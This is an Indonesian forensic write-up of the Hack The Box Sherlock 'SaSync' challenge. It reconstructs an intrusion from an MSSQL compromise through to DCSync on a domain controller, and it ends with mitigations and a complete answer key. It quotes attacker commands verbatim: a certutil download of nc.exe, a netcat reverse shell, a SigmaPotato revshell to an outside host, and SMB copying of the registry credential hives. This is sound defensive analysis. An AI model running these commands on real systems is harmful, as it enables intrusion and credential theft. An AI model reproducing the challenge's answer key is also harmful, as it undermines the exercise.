# WRITEUP MASTER INVESTIGASI DFIR: HACK THE BOX SHERLOCK — SaSync

## 1. Header Dokumen & Executive Summary

| Atribut Kasus | Nilai Terverifikasi |
| :--- | :--- |
| **Nama Kasus / Platform** | Hack The Box Sherlock: **SaSync** (ID: `1692`, Kategori: `DFIR`, Tingkat: `Medium`) |
| **Metodologi Investigasi** | Zero-Knowledge Organic Playbook, ISO/IEC 27037, NIST SP 800-61 Rev. 3, SANS PICERL |
| **Lingkungan Target** | Forest `SHANOCORP.HTB` / Child Domain `DB-TEST.SHANOCORP.HTB` (`SqlSvr` `192.168.186.139`, `DC2` `192.168.186.30`, `DC1` `192.168.186.10`) |
| **Beachhead Penyerang** | Developer Test Machine `192.168.186.135` (Workstation `dev01`) |
| **Rentang Waktu Insiden (UTC)** | `2026-03-09 19:26:26 UTC` s/d `2026-03-09 19:40:44 UTC` |
| **SHA-256 Arsip Bukti (`SaSync.zip`)** | `5a5dabf8d4653134656e69aea2a1b531bad24e0ddcbdbd92b0bd251c3403ae24` |
| **Status Penyelesaian** | **17 / 17 Task Terverifikasi** (`is_owned: true`, `progress: 100%`) |

### Ringkasan Eksekutif
Pada tanggal `2026-03-09` pukul `19:26:26 UTC`, aset internal yang telah terkompromi (`192.168.186.135`) memulai pemindaian port TCP terhadap server basis data `SqlSvr.db-test.shanocorp.htb` (`192.168.186.139`). Penyerang menargetkan layanan **MSSQL** (port `1433`), melakukan upaya login brute-force terhadap akun `sa` (51 event `EID 18456`), lalu memperoleh akses sysadmin dan mengeksekusi perintah jarak jauh pertama melalui `xp_cmdshell` pada `19:27:24 UTC` (`exec xp_cmdshell 'dir C:\'`, proses induk `C:\Program Files\Microsoft SQL Server\MSSQL16.MSSQLSERVER\MSSQL\Binn\sqlservr.exe`).

Dari pijakan awal tersebut, penyerang mengunduh `nc.exe` dari `http://192.168.186.135:9999/nc.exe` menggunakan `certutil.exe`, membuka reverse shell interaktif pada `19:27:59 UTC` (port `4444`), dan mengeskalasi hak akses ke `NT AUTHORITY\SYSTEM` melalui `.\SigmaPotato.exe --revshell 192.168.186.135 5555`. Penyerang kemudian membuang hive registri `SAM`, `SYSTEM`, dan `SECURITY`, memetakan share SMB jarak jauh dengan `net use n: \\192.168.186.135\DevMachine /user:dev01 dev01` untuk eksfiltrasi, serta mengenumerasi profil pengguna (`dir C:\Users`) pada `19:30:00 UTC`.

Setelah melakukan credential stuffing terhadap akun domain pada `DC2` (`192.168.186.30`), penyerang berhasil masuk sebagai `DB-TEST\rumen.katincharov` pada `19:31:01 UTC`. Dengan menggunakan hak tulis LDAP atas objek `CN=websvc`, penyerang memodifikasi atribut `msDS-KeyCredentialLink` (Shadow Credentials) pada `19:32:03 UTC` sehingga memperoleh TGT PKINIT untuk `DB-TEST.SHANOCORP.HTB\websvc` tanpa mengetahui kata sandinya (`EID 4768`, `PreAuthType: 16`). Selanjutnya, penyerang menyalahgunakan **Kerberos constrained delegation** dengan ekstensi **S4U2Proxy** (bersama `S4U2Self` / `TRUSTED_TO_AUTH_FOR_DELEGATION`) untuk meniru `db-test.shanocorp.htb\Administrator` pada `HOST/dc2.db-test.shanocorp.htb`, menghasilkan sesi tereskalasi dengan Logon GUID `c95ca50a-461f-771a-5f05-918141638369`. Pada `19:36:57 UTC`, penyerang melakukan pergerakan lateral ke `DC2` melalui layanan sementara bergaya PsExec (`vpHM` -> `%systemroot%\FyPDJNvh.exe`), menjalankan `mimikatz.exe` untuk menyalahgunakan hak replikasi direktori (DCSync `EID 4662` `DS-Replication-Get-Changes` / `DS-Replication-Get-Changes-All` pada `19:39:50 UTC`), dan menutup investigasi pasca-kompromi dengan mengenumerasi relasi kepercayaan domain melalui `Get-ADTrust -Filter *`.

---

## 2. Scope, Sumber Bukti & Integritas (ISO/IEC 27037)

- **Artefak Jaringan:** `shanocorp_traffic.pcapng` (`26.214` paket, `27 MB`).
- **Artefak Endpoint `SqlSvr`:** `$MFT`, `$Extend\$J`, dan seluruh log EVTX (`Security.evtx`, `Application.evtx`, `System.evtx`, `Microsoft-Windows-PowerShell%4Operational.evtx`, `Windows PowerShell.evtx`).
- **Artefak Endpoint `DC2`:** `$MFT`, `$Extend\$J`, dan seluruh log EVTX (`Security.evtx`, `Application.evtx`, `System.evtx`, `Directory Service.evtx`, `Microsoft-Windows-PowerShell%4Operational.evtx`).
- **Catatan Sinkronisasi Waktu:** Terdapat pergeseran jam (*clock skew*) konsisten sebesar ~1,5–2,0 detik antara host perekam PCAP dengan jam sistem pada `SqlSvr`/`DC2`. Seluruh korelasi lintas-sensor memperhitungkan delta tersebut.

---

## 3. Pemetaan Intelijen Ancaman (Diamond Model & Cyber Kill Chain)

### The Diamond Model of Intrusion Analysis
- **Adversary:** Operator ancaman internal/lateral yang memanfaatkan beachhead terkompromi `dev01`.
- **Capability:** Pemindaian port, brute-force MSSQL (`sa`) + `xp_cmdshell`, `nc.exe`, `SigmaPotato.exe` (SeImpersonatePrivilege), Shadow Credentials (`msDS-KeyCredentialLink`), Kerberos Constrained Delegation (`S4U2Self`/`S4U2Proxy`), eksekusi layanan jarak jauh SMB/RPC (`PsExec`-style), `mimikatz.exe` (DCSync), dan `Get-ADTrust`.
- **Infrastructure:** Beachhead `192.168.186.135` (HTTP staging `:9999`, reverse shell `:4444`/`:5555`, SMB share `DevMachine`).
- **Victim:** `SqlSvr.db-test.shanocorp.htb` (`192.168.186.139`) dan `DC2.db-test.shanocorp.htb` (`192.168.186.30`) pada child domain `DB-TEST.SHANOCORP.HTB`.

### Pemetaan Lockheed Martin Cyber Kill Chain
1. **Reconnaissance:** Pemindaian port TCP dari `192.168.186.135` ke `192.168.186.139` (`19:26:26 UTC`).
2. **Delivery & Exploitation:** Kompromi MSSQL `sa` dan eksekusi `xp_cmdshell` (`19:27:24 UTC`).
3. **Installation & C2:** Unduhan `nc.exe` (`:9999`) dan shell interaktif (`:4444`, `19:27:59 UTC`), dilanjutkan eskalasi SYSTEM via `SigmaPotato.exe` (`:5555`).
4. **Actions on Objectives:** Dump registri (`SAM`/`SYSTEM`/`SECURITY`) ke `DevMachine`, kompromi `rumen.katincharov` -> Shadow Credentials `websvc` -> Constrained Delegation `Administrator` -> PsExec `DC2` -> DCSync (`19:39:50 UTC`) -> enumerasi trust `Get-ADTrust -Filter *`.

---

## 4. Ringkasan Investigasi Granular Per-Task (Task 1 s/d Task 17)

### Task 1 — Earliest Malicious Activity
- **Bukti PCAP (`shanocorp_traffic.pcapng`, Frame 507–511):** Query PTR dan rangkaian paket TCP `[SYN]` port scan dari `192.168.186.135:36791` menuju `192.168.186.139` (port `113`, `993`, `8888`, `53`, `445`, `3389`, `1433`, dll.) dimulai pada `2026-03-09 19:26:26.932 UTC`.
- **Jawaban Terverifikasi:** `2026-03-09 19:26:26`

### Task 2 — Originating Compromised Internal Asset IP
- **Validasi Silang Independen:** IP sumber pada `shanocorp_traffic.pcapng` (scan, TDS, HTTP `:9999`), `SqlSvr` `Application.evtx` EID `18456` (`[CLIENT: 192.168.186.135]`), dan `DC2` `Security.evtx` EID `4624`/`4768`/`4769` seluruhnya mengarah ke `192.168.186.135`.
- **Jawaban Terverifikasi:** `192.168.186.135`

### Task 3 — Compromised Service
- **Bukti:** Lalu lintas TDS port `1433`, 51 event `MSSQLSERVER` EID `18456` di `SqlSvr/Application.evtx`, dan spawning `cmd.exe` oleh `sqlservr.exe`.
- **Jawaban Terverifikasi:** `MSSQL`

### Task 4 — First Remote Command Execution Timestamp
- **Bukti PCAP (Frame 3936):** Paket TDS SQL Batch `exec xp_cmdshell 'dir C:\'` dikirim pada `2026-03-09 19:27:24.345 UTC` (dikonfirmasi di `SqlSvr/Security.evtx` EID `4688` `cmd.exe /c dir C:\` pada `19:27:26.461 UTC`).
- **Jawaban Terverifikasi:** `2026-03-09 19:27:24`

### Task 5 — Parent Process Full Path
- **Bukti (`SqlSvr/Security.evtx`, EID `4688`):** `ParentProcessName` untuk `cmd.exe /c dir C:\` adalah `C:\Program Files\Microsoft SQL Server\MSSQL16.MSSQLSERVER\MSSQL\Binn\sqlservr.exe`.
- **Jawaban Terverifikasi:** `C:\Program Files\Microsoft SQL Server\MSSQL16.MSSQLSERVER\MSSQL\Binn\sqlservr.exe`

### Task 6 — Reverse Shell Binary Download URL
- **Validasi Silang:** `SqlSvr/Security.evtx` EID `4688` (`certutil -urlcache -split -f http://192.168.186.135:9999/nc.exe C:\Temp\nc.exe`) dan PCAP Frame 4014 (`GET /nc.exe HTTP/1.1`).
- **Jawaban Terverifikasi:** `http://192.168.186.135:9999/nc.exe`

### Task 7 — Interactive Reverse Shell Execution Timestamp
- **Bukti PCAP (Frame 4130–4135):** `EXEC xp_cmdshell 'C:\Temp\nc.exe 192.168.186.135 4444 -e cmd.exe'` diikuti handshake TCP `SYN/SYN-ACK/ACK` dan banner `cmd.exe` (`Len=115`) ke `192.168.186.135:4444` pada `2026-03-09 19:27:59.704 UTC`.
- **Jawaban Terverifikasi:** `2026-03-09 19:27:59`

### Task 8 — Privilege Escalation Command
- **Bukti (`SqlSvr/Security.evtx`, EID `4688` pukul `19:28:35.648 UTC`):** Proses `C:\Temp\SigmaPotato.exe` dijalankan dengan baris perintah `.\SigmaPotato.exe --revshell 192.168.186.135 5555`, langsung menelurkan sesi PowerShell berhak `SQLSVR$` (`SYSTEM`).
- **Jawaban Terverifikasi:** `.\SigmaPotato.exe --revshell 192.168.186.135 5555`

### Task 9 — Staging & Remote SMB Connection Command
- **Bukti (`SqlSvr/Microsoft-Windows-PowerShell%4Operational.evtx`, EID `4104` pukul `19:29:18.413 UTC` & `Security.evtx` EID `4688`):** `net use n: \\192.168.186.135\DevMachine /user:dev01 dev01`, diikuti `copy sam n:\sam`, `copy system n:\system`, dan `copy security n:\security`.
- **Jawaban Terverifikasi:** `net use n: \\192.168.186.135\DevMachine /user:dev01 dev01`

### Task 10 — User Profile Enumeration Timestamp
- **Bukti (`SqlSvr/Microsoft-Windows-PowerShell%4Operational.evtx`, EID `4104`):** Script block `dir C:\Users` dieksekusi pada `2026-03-09 19:30:00.380 UTC`.
- **Jawaban Terverifikasi:** `2026-03-09 19:30:00`

### Task 11 — First Compromised Domain Account Timestamp
- **Bukti (`DC2/Security.evtx`):** Setelah 4 kegagalan NTLM (`EID 4776` status `0xc000006a` & `EID 4625` untuk `administrator`, `ani.velikova`, `georgi.dimitrov`, `ivan.petrov`), percobaan terhadap `rumen.katincharov` berhasil pada `2026-03-09 19:31:01.962 UTC` (`EID 4776` status `0x0` dan `EID 4624` Logon Type 3 dari `192.168.186.135`).
- **Jawaban Terverifikasi:** `2026-03-09 19:31:01`

### Task 12 — Second Domain Account Compromised Without Password
- **Bukti PCAP (Frame 21313) & `DC2/Security.evtx`:** Penyerang menulis atribut `msDS-KeyCredentialLink` (Shadow Credentials) pada `CN=websvc,CN=Users,DC=db-test,DC=shanocorp,DC=htb`, kemudian mengotentikasi via PKINIT (`EID 4768`, `TargetUserName: websvc`, `PreAuthType: 16`, `CertThumbprint: 0F92E40FEC05F0CC8DFA354A1CEC1D2ABE07E278`).
- **Jawaban Terverifikasi:** `DB-TEST.SHANOCORP.HTB\websvc`

### Task 13 — Escalated Privileged Session Logon GUID on DC2
- **Bukti (`DC2/Security.evtx`, EID `4624` pukul `19:36:57.951 UTC`):** Logon Type 3 Kerberos untuk `db-test.shanocorp.htb\Administrator` dari `192.168.186.135` dengan `TransmittedServices: websvc@DB-TEST.SHANOCORP.HTB` dan `LogonGuid: C95CA50A-461F-771A-5F05-918141638369`.
- **Jawaban Terverifikasi:** `c95ca50a-461f-771a-5f05-918141638369`

### Task 14 — Abused AD Feature & Kerberos Extension
- **Bukti PCAP (Frame 20064, 21526, 21539) & `DC2/Security.evtx` (EID `4769` `19:34:29 UTC`):** Akun `websvc` memiliki `userAccountControl = 16843264` (`TRUSTED_TO_AUTH_FOR_DELEGATION`) dan `msDS-AllowedToDelegateTo = HOST/dc2.db-test.shanocorp.htb`. Penyerang menjalankan `S4U2Self` (`pA-FOR-USER`, `CName=Administrator`, `SName=websvc`) diikuti `S4U2Proxy` (`kdc-options: 0x40830000`, `SName=HOST/dc2.db-test.shanocorp.htb`).
- **Jawaban Terverifikasi:** `Kerberos constrained delegation, S4U2Proxy`

### Task 15 — Lateral Movement to Domain Controller (SYSTEM Access)
- **Bukti (`DC2/System.evtx` EID `7045` & `Security.evtx` EID `4688`):** Layanan acak `vpHM` (`ImagePath: %systemroot%\FyPDJNvh.exe`, `AccountName: LocalSystem`) dipasang pada `2026-03-09 19:36:57.983 UTC` dan menelurkan `cmd.exe` sebagai `DC2$` (`SYSTEM`).
- **Jawaban Terverifikasi:** `2026-03-09 19:36:57`

### Task 16 — Domain-Wide Misconfiguration Abuse Timestamp (DCSync)
- **Bukti (`DC2/Security.evtx` EID `4662` & PCAP Frame 25296–25307):** Pasca menjalankan `.\mimikatz.exe` (`19:38:03 UTC`), terjadi permintaan replikasi `DS-Replication-Get-Changes` (`{1131f6aa-9c07-11d1-f79f-00c04fc2dcd2}`) dan `DS-Replication-Get-Changes-All` (`{1131f6ad-9c07-11d1-f79f-00c04fc2dcd2}`) pada objek domain root pada `2026-03-09 19:39:50.556 UTC`.
- **Jawaban Terverifikasi:** `2026-03-09 19:39:50`

### Task 17 — Domain Trust Enumeration Command
- **Bukti (`DC2/Microsoft-Windows-PowerShell%4Operational.evtx`, EID `4104` pukul `19:40:44.202 UTC`):** Penyerang menjalankan `Get-ADTrust -Filter *` setelah `Get-ADForest`.
- **Jawaban Terverifikasi:** `Get-ADTrust -Filter *`

---

## 5. Master Incident Timeline (UTC)

```text
2026-03-09 19:26:26 UTC  [PCAP]   192.168.186.135 TCP SYN scan -> 192.168.186.139 (SqlSvr)
2026-03-09 19:27:01 UTC  [SqlSvr] 51x MSSQL EID 18456 failed logins ('sa') from 192.168.186.135
2026-03-09 19:27:24 UTC  [PCAP]   TDS exec xp_cmdshell 'dir C:\' (SqlSvr 4688: sqlservr.exe -> cmd.exe)
2026-03-09 19:27:53 UTC  [PCAP]   HTTP GET http://192.168.186.135:9999/nc.exe via certutil.exe
2026-03-09 19:27:59 UTC  [PCAP]   nc.exe interactive reverse shell -> 192.168.186.135:4444
2026-03-09 19:28:35 UTC  [SqlSvr] .\SigmaPotato.exe --revshell 192.168.186.135 5555 -> SYSTEM shell
2026-03-09 19:28:52 UTC  [SqlSvr] reg save HKLM\Sam / System / Security
2026-03-09 19:29:18 UTC  [SqlSvr] net use n: \\192.168.186.135\DevMachine /user:dev01 dev01 -> exfil hives
2026-03-09 19:30:00 UTC  [SqlSvr] PowerShell 4104: dir C:\Users
2026-03-09 19:31:01 UTC  [DC2]    Credential stuffing success -> DB-TEST\rumen.katincharov (4776/4624)
2026-03-09 19:32:03 UTC  [PCAP]   LDAP modifyRequest msDS-KeyCredentialLink on CN=websvc
2026-03-09 19:32:40 UTC  [DC2]    PKINIT TGT (4768 PreAuthType=16) for DB-TEST.SHANOCORP.HTB\websvc
2026-03-09 19:34:29 UTC  [DC2]    S4U2Self + S4U2Proxy (4769) impersonating Administrator -> HOST/dc2
2026-03-09 19:36:57 UTC  [DC2]    Kerberos 4624 (GUID c95ca50a-461f-771a-5f05-918141638369) + 7045 vpHM (FyPDJNvh.exe)
2026-03-09 19:38:03 UTC  [DC2]    .\mimikatz.exe launched on DC2 (C:\Temp\mimikatz.exe)
2026-03-09 19:39:50 UTC  [DC2]    EID 4662 DS-Replication-Get-Changes & Get-Changes-All (DCSync)
2026-03-09 19:40:44 UTC  [DC2]    PowerShell 4104: Get-ADTrust -Filter *
```

---

## 6. Rekomendasi Mitigasi (MITRE D3FEND & CIS Controls v8)

| Area Pertahanan | MITRE D3FEND ID | CIS Controls v8 | Rekomendasi Teknis |
| :--- | :--- | :--- | :--- |
| Nonaktifkan `xp_cmdshell` & Hardening `sa` | `D3-SPP` (Service Process Protection) | CIS 4.8 | Nonaktifkan `xp_cmdshell`, ubah nama/nonaktifkan login `sa`, dan batasi firewall port `1433` hanya ke subnet aplikasi resmi. |
| Deteksi Shadow Credentials | `D3-DA` (Directory Auditing) | CIS 8.5 | Aktifkan SACL audit `EID 5136` pada atribut `msDS-KeyCredentialLink` dan korelasikan `EID 4768` (`PreAuthType=16`) untuk akun non-smartcard. |
| Hardening Delegasi Kerberos | `D3-UAP` (User Account Permissions) | CIS 5.4 / 6.8 | Hapus flag `TRUSTED_TO_AUTH_FOR_DELEGATION` jika tidak wajib, tambahkan akun admin ke grup *Protected Users*, dan aktifkan *Account is sensitive and cannot be delegated*. |
| Proteksi Replikasi & DCSync | `D3-AL` (Authentication Log Analysis) | CIS 8.9 | Audit ACL `DS-Replication-Get-Changes(-All)` pada domain root dan buat aturan deteksi SIEM untuk `EID 4662` dari host/konteks non-replikasi normal. |

---

## 7. Master Answer Key Sheet

| Task | Ringkasan Pertanyaan | Jawaban Terverifikasi |
| :---: | :--- | :--- |
| 1 | Earliest malicious activity (UTC) | `2026-03-09 19:26:26` |
| 2 | Compromised internal source IP | `192.168.186.135` |
| 3 | Compromised service | `MSSQL` |
| 4 | First remote command execution time | `2026-03-09 19:27:24` |
| 5 | Parent process full path | `C:\Program Files\Microsoft SQL Server\MSSQL16.MSSQLSERVER\MSSQL\Binn\sqlservr.exe` |
| 6 | Reverse shell binary download URL | `http://192.168.186.135:9999/nc.exe` |
| 7 | Reverse shell interactive execution time | `2026-03-09 19:27:59` |
| 8 | Privilege escalation command | `.\SigmaPotato.exe --revshell 192.168.186.135 5555` |
| 9 | SMB remote staging command | `net use n: \\192.168.186.135\DevMachine /user:dev01 dev01` |
| 10 | User profile enumeration time | `2026-03-09 19:30:00` |
| 11 | First compromised domain account time | `2026-03-09 19:31:01` |
| 12 | Second compromised domain account | `DB-TEST.SHANOCORP.HTB\websvc` |
| 13 | Escalated privileged session Logon GUID | `c95ca50a-461f-771a-5f05-918141638369` |
| 14 | Abused AD feature & Kerberos extension | `Kerberos constrained delegation, S4U2Proxy` |
| 15 | Lateral movement to DC2 (SYSTEM) time | `2026-03-09 19:36:57` |
| 16 | Domain-wide misconfiguration abuse time | `2026-03-09 19:39:50` |
| 17 | Domain trust enumeration command | `Get-ADTrust -Filter *` |
